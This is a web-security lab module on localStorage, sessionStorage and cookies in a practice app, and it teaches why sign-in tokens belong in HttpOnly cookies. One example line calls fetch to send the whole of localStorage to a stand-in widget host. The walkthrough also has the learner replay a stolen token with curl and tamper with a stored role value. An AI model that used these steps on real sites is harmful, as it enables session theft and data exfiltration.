# Web storage and cookies

## What you'll learn
- What localStorage and sessionStorage are, and how to use them
- When a cookie is better, and when storage is better
- Why the key to an account does not belong into localStorage
- How a page cleans up at the sign-out

## Two drawers in the browser
Cookies were made for the server. Later, the browsers got a place for scripts: the **web storage**. It holds pairs of a key and a text. There are two drawers:

| | `localStorage` | `sessionStorage` |
|---|---|---|
| Lives | Until somebody deletes it | Until the tab is closed |
| Seen by | All tabs of this origin | Only this one tab |
| Good for | Colours, language, a game | A draft, a form with several steps |

```
localStorage.setItem('theme', 'dark')
localStorage.getItem('theme')        'dark'
localStorage.removeItem('theme')
localStorage.clear()
```

Both hold only text, and only a few megabytes, usually 5 for each drawer. You find them in the DevTools, in `Storage`. Click a value to change it.

For more data there is **IndexedDB**, a small database in the browser. It follows the same rules, and it is not part of this lab.

## Cookie or storage?

| | Cookie | Web storage |
|---|---|---|
| Size | 4096 bytes | About 5 MB |
| Travels to the server | **By itself**, with each fitting request | Never by itself. A script must do it |
| Can be hidden from scripts | Yes, with `HttpOnly` | **No** |
| End | You can set a time | None |
| Belongs to | Host, path, sometimes the whole domain | One **origin** |
| Danger | Forged requests (CSRF) | Every script on the page can read all of it |

An **origin** is scheme, host and port together. `https://notes.harbourline.lab` and `http://notes.harbourline.lab` are two origins, with two separate storages. The lab "The same-origin policy" is about this.

## Whose script is it?
Look at this line in a page:

```
<script src="https://widgets.example/weather.js"></script>
```

The file comes from a stranger. But it runs **inside our page**, with all rights of our page. The browser does not ask where it was loaded from. It can read the whole storage, all cookies without `HttpOnly`, and everything that you type.

The danger does not have to come on the first day. The company can be sold or broken into, and the next version of the file is a different one. With one line, the script sends everything home:

```
fetch('https://widgets.example/collect', { method: 'POST', body: JSON.stringify(localStorage) })
```

The same is true for a script that an attacker writes into the page through a mistake (**XSS**).

What helps:

| Step | Effect |
|---|---|
| Load as few foreign scripts as possible | The best protection |
| A Content Security Policy with `script-src` and `connect-src` | Only known places, see the module "HTTP in depth" |
| The attribute `integrity` (SRI) | The browser refuses a file that has changed |
| Put the widget into a frame | It gets an origin of its own, and cannot reach the page |

## The key to the account
Many apps get a **token** after the sign-in: a long text that proves who you are. It is easy to put it into `localStorage`. But then every script can take it, use it from another computer, and nobody notices.

OWASP advises against it: no session ids and no tokens in web storage. The better place is a cookie with `HttpOnly`, `Secure` and `SameSite`. The script of the app does not need to see it, because the browser adds it by itself.

Nothing is free: a cookie brings the question of forged requests back. You know the answers from the last lab, and `SameSite` is the first of them.

In Pier Notes, you choose the place in `/srv/notes/settings.py`:

| Setting | Values |
|---|---|
| `TOKEN_STORE` | `"localStorage"` or `"cookie"` |
| `CLEAR_SITE_DATA` | `True` or `False` |
| `WIDGET` | `True` or `False` |

After a change: `sudo systemctl restart notes`, and sign in again.

## The browser belongs to the user
An app may keep `role=staff` in the storage, so that it shows the right buttons at once. That is fine. But it is only decoration. The user can change the entry with one click. The server must check **each** request itself, and answer with 403 if somebody has no right to do this.

A good question for each entry: what happens if the user changes it? If the answer is "he sees other colours", all is well.

## Cleaning up
After the sign-out, nothing private should stay on the computer. The next person may be a stranger. A script can call `localStorage.clear()`. The server can do it with one header:

```
Clear-Site-Data: "cookies", "storage"
```

The browser then deletes the cookies of the site and the storage of the origin. The quotes belong to the values. It works only over https.

## Walkthrough
1. Sign in, press `Dark colours`. `DevTools`, `Storage`, `Local storage`.
2. Read the keys and the values.
3. Type into `New note`. Look into `Local storage` and `Session storage`.
4. Menu, `Close and reopen the browser`. Open `https://notes.harbourline.lab/`, and look into both again.
5. `Console`: `localStorage.setItem('ship', 'Tern')`
6. `Network`, the request `notes`, `Headers`, `Request headers`.
7. `Local storage`: click the value of `role`, write `admin`. Reload, and press the button.
8. Open `http://notes.harbourline.lab/`.
9. Open `https://widgets.example/seen`.
10. `curl -H 'Authorization: Bearer tok-...' https://notes.harbourline.lab/api/notes`, with the token from step 9.
11. `TOKEN_STORE = "cookie"`, `sudo systemctl restart notes`, sign in.
12. Open `https://widgets.example/seen` again.
13. `WIDGET = False` and `CLEAR_SITE_DATA = True`, restart.
14. Open the app, and press `Sign out`.

## Further reading
- [Web Storage API, MDN](https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API)
- [HTML5 Security Cheat Sheet, OWASP](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#local-storage)
- [Clear-Site-Data, MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Clear-Site-Data)
